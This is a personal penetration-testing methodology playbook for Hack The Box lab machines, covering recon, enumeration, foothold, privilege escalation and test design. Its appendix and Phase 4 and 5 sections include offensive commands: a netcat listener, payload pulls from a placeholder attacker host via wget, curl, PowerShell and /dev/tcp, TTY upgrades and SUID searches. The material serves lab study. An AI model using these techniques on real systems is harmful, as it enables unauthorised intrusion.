---
title: "HTB Playbook"
tags:
  - HTB
  - Methodology
---

Personal working document. Three rules above all else:

1. **Observation before tooling.** Understand what the target does before choosing a command.
2. **A finding is not a primitive.** Ask what you can *do* with it.
3. **Timebox anything that does not produce a primitive.**

---

## 0. How to use this

- Read Part 2 at the start of every box.
- Keep Part 1 (primitive inventory) open in your notes the whole time.
- Before declaring *anything* a dead end, check Part 5.
- When a test fails, use the decision trees in Part 7 before changing the payload.
- At the end of the box, fill in Part 9 and add any new mistake to Part 6.

---

# Part 1 - The Primitive Model

## 1.1 Definitions

| Term | Meaning |
|---|---|
| **Vulnerability** | The flaw itself (`strcmp` type juggling, XXE, Log4Shell, weak sudo rule). |
| **Primitive** | The smallest reliable *capability* you gain from it ("read files as www-data", "write to a privileged-executed script"). |
| **Exploit / chain** | Primitives combined to reach an objective (user, root, DA). |

A primitive is not necessarily a bug. "Unauthenticated TFTP upload" and "MongoDB with no auth" are primitives that exist because the software is working as configured.

## 1.2 Primitive categories

| Category | Question it answers | Typical sources |
|---|---|---|
| **READ** | What data can I retrieve? | LFI/RFI, XXE, SQLi, path traversal, config leaks, backup files, source disclosure |
| **WRITE** | What can I create or modify? | File upload, TFTP/FTP write, DB write, template/plugin edit, writable scripts, log injection |
| **EXEC** | Can I run code or commands? | Webshell, RCE, deserialization, command injection, scheduled task, service binary |
| **AUTH** | Who can I become? | Login bypass, default creds, cracked/reused passwords, SSH keys, DB admin insert, token forgery |
| **NETWORK** | What can the target reach that I can't? | SSRF, JNDI callback, port forward, tunnel, internal-only service |
| **PRIV-EXEC** | Can I execute as a *higher* identity? | `sudo`, SUID, groups (lxd/docker/disk), cron/timers, SYSTEM/Administrator tasks, service ACLs |
| **INFO** | What did I learn? | Version banners, paths, usernames, error messages, source code |

## 1.3 Constraints are part of the primitive

Never record "arbitrary file read." Record the real thing:

> READ - any file readable by `www-data`, via `?page=` LFI, host-scoped, no directory listing.

Constraints to always note:

- **Identity**: which user/process executes it?
- **Scope**: which host, path, port, tenant?
- **Reliability**: deterministic? rate-limited? timing-dependent?
- **Side effects**: does it crash, log, alert, or overwrite anything?

## 1.4 Primitive inventory (copy into every notes file)

```
PRIMITIVES
  READ   :
  WRITE  :
  EXEC   :
  AUTH   :
  NETWORK:
  PRIV   :
  INFO   :

OBJECTIVE
  user :
  root :

GAP
  Smallest missing primitive:

COMBINATIONS TO TRY
  -
```

Re-read this after **every** stage. Two questions:

1. **What pairs combine?** read + write, write + priv-exec, auth + network, info + auth.
2. **What is the smallest missing primitive** between here and the objective?

---

# Part 2 - Playbook for the Next Box

## Phase 0 - Setup (5 minutes, before touching the target)

- [ ] Create the notes file with the template in Part 8.
- [ ] Confirm VPN is up; note your `tun0` IP. Confirm target IP and any hostnames.
- [ ] Add hostnames to `/etc/hosts` once discovered.
- [ ] Verify toolkit once, locally:
  - [ ] nmap, and a UDP scan that actually returns results
  - [ ] `feroxbuster` / `gobuster` / `ffuf` + SecLists present
  - [ ] `nc`/`ncat`, a working listener, Python HTTP server
  - [ ] TTY upgrade snippet (python pty / `script`)
  - [ ] File transfer method: HTTP pull, TCP pull, base64 fallback
  - [ ] Linux and Windows enumeration scripts (linpeas / winpeas)
  - [ ] Reverse-shell one-liners (bash, PHP, PowerShell)
  - [ ] Hash tools (hashcat/john), wordlists
- [ ] Pre-stage anything heavy **now** (LXD minirootfs, nc binaries, tools). Do not build or download mid-box unless necessary.

**Rule:** a tool failure on the box must mean *target* failure, never *my toolkit* failure.

## Phase 1 - Recon (first 20 minutes)

Goal: complete service picture and versions. No exploitation.

- [ ] Full TCP sweep, all 65535 ports, fast rate.
- [ ] Service/version/script scan against **only** the open ports.
- [ ] UDP: top 100 first, then expand if anything is odd or the box hints at UDP.
- [ ] Re-verify UDP "open" results (`--reason`, repeat) - high UDP ports give false positives.
- [ ] Record for each port: service, version, banner, TLS cert CN/SAN, HTTP title/headers.
- [ ] Note anything non-standard: high ports, custom banners, expired certs, odd hostnames.

Service triage matrix (fill it in):

| Port | Service | Version | Known issues (versiontoCVE) | Next enumeration |
|---|---|---|---|---|
| | | | | |

**Rules**
- Do not start exploiting while the scan runs. Finish the picture first.
- A version is a *lead*, not a vulnerability. Verify the sink later (Part 3).
- If a port is filtered, note it; retry from a different source port or with different scan type before assuming it's closed.

## Phase 2 - Enumeration

### 2.1 Web (in this order)

- [ ] Load the app and **walk it manually**: every link, form, button, role.
- [ ] Read the requests, not just the page: use DevTools Network or Burp. How does it load content? Any `?file=`, `?page=`, `?id=`, `?url=`, `?template=`?
- [ ] Check the boring files: `robots.txt`, `sitemap.xml`, `.git/`, `.env`, backups, source maps, `README`, `CHANGELOG`.
- [ ] Directory + **file extension** enumeration. Directories alone miss the interesting files.
  - Extensions depend on stack: `php,html,txt,bak,old,zip,tar,gz,swp,save,orig,log,json,yml,env`
  - Include editor/deployment leftovers (`.swp`, `~`, `.bak`) - they leak source.
- [ ] Vhost / subdomain enumeration, both `Host:` header fuzzing and DNS.
- [ ] Read front-end JS for **routes and API endpoints**, not for exploits. Endpoints and parameters are the value.
- [ ] Auth surfaces: login, registration, password reset, API tokens, "remember me", invite codes.
- [ ] Try a *small, deliberate* set of default creds, then stop. Do not brute force until you have a reason.
- [ ] Identify the stack and exact versions (headers, cookies, error pages, static assets).
- [ ] Check both HTTP and HTTPS, and both IP and hostname - behavior often differs.

### 2.2 Other services

| Service | What to check |
|---|---|
| SMB | shares, null/guest session, permissions, readable files, signing |
| NFS | `showmount -e`, exports, `no_root_squash`, UID mapping |
| FTP/TFTP | anonymous access, write permission, served root directory |
| DNS | zone transfer, subdomains, TXT records |
| LDAP/AD | anonymous bind, naming context, users, SPNs, password policy |
| Databases | default creds, auth disabled, bound to localhost, config files |
| RPC/WinRM/SSH | users, keys, allowed auth methods |
| SNMP | community strings, readable OIDs |

### 2.3 Configuration beats guessing

Whenever you have any file read (LFI, XXE, traversal, shell), **read the service's own config and logs before guessing paths**:

- Web server config to document root, vhosts, auth files, log paths
- Daemon config to served directories, write permissions, run-as user
- App config to DB creds, API keys, secrets, includes
- Logs to real filesystem paths, real filenames, versions, errors

If you catch yourself typing a guessed path three times, stop and go read the config.

## Phase 3 - Hypotheses and Initial Access

Write **three** hypotheses before exploiting. Each needs evidence and a cheap test:

```
H1: <claim>        Evidence: ...        Test: ...        Cost: low/med/high
H2: ...
H3: ...
```

- Rank by *cost to test* and *impact if true*.
- Run the cheapest **discriminating** test first.
- Change one variable per test.
- If a test can't distinguish between "not vulnerable" and "my test is broken," redesign it (Part 3).

Before any exploit:

- [ ] Exact version confirmed?
- [ ] Exact endpoint/parameter confirmed?
- [ ] Does the payload match the actual sink (not just the CVE name)?
- [ ] Is the success signal observable (response change, file write, OOB callback)?

## Phase 4 - Foothold Discipline

- [ ] Prefer **SSH** over a webshell when you have credentials or a key - stable and interactive.
- [ ] Otherwise catch the reverse shell, then upgrade to a TTY as soon as practical.
- [ ] Immediately record: `id`, `hostname`, `uname -a` / `systeminfo`, `pwd`, current privileges.
- [ ] Grab the user flag and save it in notes.
- [ ] Note the **exact identity and constraints** of this shell in the primitive inventory.
- [ ] Start Phase 5 immediately; do not stop to celebrate or wander.

TTY upgrade reminder:

```bash
# on target
python3 -c 'import pty; pty.spawn("/bin/bash")'
# locally
Ctrl-Z
stty raw -echo; fg
# then in the shell
export TERM=xterm-256color
stty rows 40 columns 120
```

If Python is missing, try `script -qc /bin/bash /dev/null` or `socat`.

## Phase 5 - Local Enumeration (never skip)

### Linux

- [ ] `id`, `sudo -l`, `groups`, `getent passwd`, home directories
- [ ] SUID/SGID binaries, file capabilities
- [ ] Cron jobs and systemd timers - **who runs them, from where, how often**
- [ ] Writable files/directories, especially anything executed by root
- [ ] Running services, listening sockets, processes and their owners
- [ ] SSH keys, `authorized_keys`, shell history, environment variables
- [ ] App/service configs; grep the filesystem for `password`, `secret`, `token`, `passwd`
- [ ] Mounts, kernel version, installed packages
- [ ] Group memberships that grant root-equivalence: `lxd`, `docker`, `disk`, `adm`, `shadow`

### Windows

- [ ] `whoami /all`, `whoami /priv`, `whoami /groups`
- [ ] `systeminfo`, `net user`, `net localgroup administrators`
- [ ] Services: unquoted paths, weak ACLs, writable binaries, run-as account
- [ ] Scheduled tasks: **if the list is empty, query the process tree instead** - tasks can be hidden from non-admins
- [ ] Autoruns, startup folders, logon scripts
- [ ] Writable directories in privileged contexts, `AlwaysInstallElevated`
- [ ] Saved credentials, DPAPI, PowerShell history, unattend files, SSH keys
- [ ] App configs and web roots (`C:\xampp\htdocs`, `C:\inetpub`, `Program Files`)

**Rule:** enumerate manually enough to understand automated-tool output. Never run linpeas/winpeas and blindly chase a line.

## Phase 6 - Privilege Escalation

For every candidate, answer four questions *before* acting:

1. **What** is executed? (script, binary, service, task, config)
2. **As whom** is it executed? (and how do I *know*, not assume?)
3. **When / how** is it triggered? (schedule, login, reboot, request)
4. **What do I control** about it? (file contents? directory? name resolution? arguments? environment?)

Then pick the **simplest** influence:

- Modify the object you control (writable script/task/service binary).
- Do not invent a hijack (PATH, DLL, name resolution) unless you *actually* control a directory/name earlier in the resolution order.

Before the trigger:

- [ ] Backup the original if practical.
- [ ] Do **not** run the privileged trigger manually - that executes as *you* and gives a misleading result.
- [ ] Note the expected cadence and wait through at least one full cycle.
- [ ] On callback, immediately run `whoami` / `whoami /groups` / `id`.

Avoid kernel exploits by default: they can crash the box and are rarely the intended path on HTB.

## Phase 7 - Wrap-Up and Retro

- [ ] Both flags captured and recorded.
- [ ] Root shell identity confirmed.
- [ ] Note the full primitive chain, in order.
- [ ] Fill in the retro (Part 9).
- [ ] Add any new failure mode to Part 6.

---

# Part 3 - Test Design and Payload Discipline

Most "the exploit doesn't work" moments are **bad tests**, not bad payloads.

## 3.1 Before sending anything

Write down:

```
Test:
Payload:
Expected observable:
What silence would mean:
Negative control:
```

If "silence" can mean three different things, the test is broken.

## 3.2 Isolate the chain

Break every exploit into links and verify each one:

```
payload construction to transport/encoding to target input point to parser/sink to side effect to observation
```

- Prove **reachability** first with a trivial callback.
- Use an OOB collaborator (DNS + HTTP) to remove your listener, interface, and firewall from the equation.
- Once a callback works, add one link at a time.

## 3.3 Common invalid-test traps (all seen in past boxes)

| Bad test | Why it's invalid | Correct test |
|---|---|---|
| `ldap://<IP>` then watch UDP/53 | No DNS lookup for a bare IP | Use an OOB hostname, or watch the actual LDAP port |
| HTTP 200 means exploited | 200 is often the normal error path | Require OOB callback or a concrete side effect |
| Run the scheduled script manually, judge the task | You executed it as yourself | Trigger only via the scheduler; check identity |
| "No callback, payload must be wrong" | Network/listener/encoding could be at fault | Isolate each link first |
| "Sink is vulnerable because version matches" | Version ≠ reachable sink | Confirm endpoint + parameter + behavior |
| Guessed file path returns nothing | Could be wrong path or no permission | Read config/logs for the authoritative path; test a known-good file |

## 3.4 CVE / PoC discipline

- [ ] Confirm **exact** version, not just product.
- [ ] Confirm the vulnerable **endpoint and parameter**.
- [ ] Confirm the PoC's **sink** matches the code path you have (e.g. `newInstance()` vs `getOutputProperties()`).
- [ ] Prefer a minimal callback over a full exploit first.
- [ ] Timebox tool-building. If a build fights you for >20 minutes, look for a prebuilt alternative or a different vector.
- [ ] Do not trust AI-generated writeups. Verify claims against the code or a second source.

---

# Part 4 - Execution Context Rules

You lose more time here than anywhere else.

## 4.1 There are always at least three shells

1. **Your local shell** - expands variables, interprets quotes and redirections.
2. **The transport/API layer** - e.g. `Runtime.exec(String)` splits on whitespace and has **no shell**.
3. **The target shell** - parses what finally arrives.

Quote for layer 1, design for layer 2, test for layer 3.

Practical rules:

- Use **single quotes**, a **quoted heredoc**, or a Python `subprocess` wrapper to control exactly what leaves your machine.
- `printf '%q'` is a display escape, not the raw value. Inspect with `od -An -c`.
- Bash parses redirections **before** expansion - don't put `${IFS}` inside a redirection target.
- If `bash` isn't found by bare name in a Java-spawned process, use its absolute path.

## 4.2 Identity and triggering

- Which user runs the process? How do you know?
- What is the **working directory**? (Scheduled tasks often start in `System32`, not the script's folder.)
- What is the **PATH** the process sees?
- Where does `sudo`/authorization apply - to the local client or to the remote server?
- If a task is invisible in `schtasks`, use process trees, creation times, and parent PIDs as evidence.

## 4.3 Verification

- Every shell: `whoami` / `id` immediately.
- Every privileged action: confirm the resulting identity, not just that *something* happened.
- Every file you modify: re-read it to confirm the change persisted.

---

# Part 5 - Anti-Rabbit-Hole Protocol

## 5.1 The 15-minute rule

Any lead that has not produced a primitive in **15 minutes** gets parked:

```
PARKED
  Lead:
  Time spent:
  Why parked:
  Revisit if:
```

## 5.2 The primitive gate

Before investing in anything, ask:

> Does this give me READ, WRITE, EXEC, AUTH, NETWORK, or PRIV-EXEC - directly or as a clear step toward one?

If no: park it.

## 5.3 Decoy indicators

- Heavy obfuscation with no live network/crypto behavior (a landing page generator).
- Scanner hygiene findings: missing `HttpOnly`, old banner, missing headers, TLS quirks.
- Elegant front-end JS with no server-side trust boundary.
- A "vulnerability" whose PoC doesn't match the sink.
- Anything that only becomes exploitable after you also assume a second unrelated bug.

Ask: **"Why would the author put this here?"** Sometimes the honest answer is "to waste my time."

## 5.4 Stop-the-line rules

- If you are fighting tooling for 20 minutes, switch tools or change vectors.
- If you have said "nothing interesting" without a search log, you haven't enumerated.
- If you are on your third guess at a path, go read a config.
- If a test result is ambiguous, fix the test before changing the payload.
- If you feel the urge to ask "what command/wordlist/flag?", first write what you **observed**.

---

# Part 6 - Past Mistakes to Reminders

| # | Mistake | Where it happened | Reminder |
|---|---|---|---|
| 1 | Asked for wordlists/flags before inspecting the app | Included, Base | Read the app's requests first. Parameters often name the entry point. |
| 2 | Called `/var/www` a dead end after a shallow look | Base | "Nothing interesting" is not a finding. Search recursively, include config/hidden files, grep for secrets, enumerate users and `sudo -l`. |
| 3 | Chased scanner hygiene and boilerplate JS | Markup | `HttpOnly`/`postMessage`/console shims are noise unless chained to a real bug. |
| 4 | Fully deobfuscated a decoy | Management | Timebox. Check runtime behavior early; a key shipped to the browser is not a secret, and a static landing page is not an attack path. |
| 5 | Watched DNS for an `ldap://<IP>` payload | Unified | Know what your payload actually triggers. Isolate the chain before blaming the payload. |
| 6 | Treated HTTP 200 as exploit success | Management | Require OOB callback or a concrete side effect. |
| 7 | Ran the scheduled script manually, then judged the task | Markup | Manual execution runs as you. Trigger only via the scheduler and check identity. |
| 8 | Hijacked PATH instead of editing the writable script | Markup | Modify the object you actually control. Don't invent a primitive you don't have. |
| 9 | Assumed hidden task = no task | Markup | Absence of visibility is not absence of existence. Use process evidence. |
| 10 | Guessed web paths instead of reading server config | Markup, Included | Config and logs give authoritative roots, filenames, and users. |
| 11 | Over-transferred a large image over TFTP | Included | Check existing images/containers first; right-size artifacts; test TCP/HTTP pull. |
| 12 | Hunted a "clean netcat" | Markup | Use existing capabilities. A PowerShell one-liner needs no binary. |
| 13 | Fought Java build/module issues before verifying the sink | Management | Verify version + endpoint + sink first; timebox builds; prefer prebuilt tooling. |
| 14 | Mixed up quoting layers / remote-schema semantics | Management | Three shells. Ask which process, as which user, parses what. |
| 15 | Wanted the next step instead of combining primitives | Included | Lay all primitives on the table and ask what pairs. |
| 16 | Trusted an AI PoC with a mismatched sink | Management | Verify the sink against the code before investing. |
| 17 | Cracked the wrong hashes (web users vs service accounts) | Management | Identify what a credential is *for* before spending time on it. |
| 18 | Declared "can't find the task" and stalled | Markup | Look for behavioral evidence: process trees, creation times, recurring children. |

## Keep doing these

- Actually trying things rather than only asking.
- Correcting yourself when evidence changes.
- Persisting through a long build/debug session.
- Writing down what you found before moving on.

---

# Part 7 - Debug Decision Trees

## 7.1 No callback

1. Is the listener actually bound and reachable? Test from another host.
2. Has the target **ever** connected inbound to you on any port? If never, prove reachability first.
3. Is the address/protocol right? (`ldap://IP` performs no DNS lookup; `dns://` needs a hostname.)
4. Did the payload survive transport? Check quotes, JSON escaping, double-encoding, shell expansion.
5. Does the input actually reach the sink? Compare response body/status/timing per field, one at a time.
6. Is the sink enabled? (version, config, disabled feature.)

## 7.2 File read fails

1. Does a known-good file work (`/etc/passwd`, `C:/Windows/win.ini`)?
2. Is the path authoritative? Read the server/app config and logs.
3. Does the executing account have permission on that file?
4. Is the content breaking the parser? Try a base64 stream filter.
5. Are there wrapper/suffix/prefix constraints on the parameter?
6. Is it blind? Switch to OOB exfiltration.

## 7.3 Priv-esc callback never arrives

1. Did I trigger it manually? (If yes, the result is invalid.)
2. Is the object actually executed on a schedule? Evidence: process tree, creation times, recurring children.
3. As whom does it run, and from what working directory?
4. Does my payload binary match the architecture and survive AV?
5. Did my file change persist, or was it reverted/replaced?
6. Is the trigger interval longer than I waited?

## 7.4 Public exploit fails

1. Exact product **and** version?
2. Exact endpoint and parameter?
3. Does the exploit's sink match this build's classes/paths/libs?
4. Are required dependencies/classpath entries present?
5. In-band or OOB? Did I pick the right mode?
6. Timebox exceeded to try a different CVE or a manual primitive.

---

# Part 8 - Notes Template

```markdown
# Box: <name>  |  IP: <ip>  |  OS: <linux/windows>  |  Date:

## Ports / Services / Versions
-

## Hostnames / vhosts
-

## Credentials found
| User | Secret | Source | Works on |
|---|---|---|---|

## PRIMITIVES
  READ   :
  WRITE  :
  EXEC   :
  AUTH   :
  NETWORK:
  PRIV   :
  INFO   :

## Chain so far
1.

## Dead ends (with reason)
-

## Parked leads
-

## Open questions
-

## Next 3 actions
1.
2.
3.
```

---

# Part 9 - End-of-Box Retro

Answer in one or two lines each:

1. What took the longest, and was it knowledge or process?
2. Which signal did I ignore the longest?
3. Which primitive was I missing, and when did it actually become available?
4. Did I run any invalid test? Which one?
5. Where did tooling cost me time?
6. What is the one habit I will change next box?
7. Add any new failure mode to Part 6.

---

# Appendix - Quick Reference

## Recon

```bash
# full TCP
nmap -p- --min-rate 2000 -oA scans/alltcp <IP>
# service/script scan on open ports only
nmap -p<ports> -sCV -oA scans/services <IP>
# UDP top ports, verify openness
nmap -sU --top-ports 100 --reason -oA scans/udp <IP>
```

## Web

```bash
ffuf -u http://<host>/FUZZ -w <wordlist> -e .php,.txt,.bak,.old,.zip,.swp -ac
feroxbuster -u http://<host>/ -w <wordlist> -x php,txt,bak,old,zip
ffuf -u http://<host>/ -H "Host: FUZZ.<domain>" -w <subdomains> -ac
```

## Shells and transfer

```bash
# listener
nc -lvnp <port>
# serve files
python3 -m http.server 80
# pull from target (Linux)
wget http://<you>/file -O /tmp/file
curl http://<you>/file -o /tmp/file
# pull from target (Windows PowerShell)
Invoke-WebRequest http://<you>/file -OutFile file
# bash /dev/tcp fallback
cat < /dev/tcp/<you>/<port> > file
```

## TTY upgrade

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# local: Ctrl-Z; stty raw -echo; fg
export TERM=xterm-256color
```

## Linux privesc quick pass

```bash
id; sudo -l; getent passwd; ls -la /home
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
ls -la /etc/cron* /etc/systemd/system 2>/dev/null
ps aux --forest
```

## Windows privesc quick pass

```powershell
whoami /all
systeminfo
net user
net localgroup administrators
Get-ScheduledTask
Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,CommandLine
icacls <path>
```

---

**Final reminder:** the box rewards *evidence to primitive to smallest test to combine*. Not tool names, not wordlists, not flags.
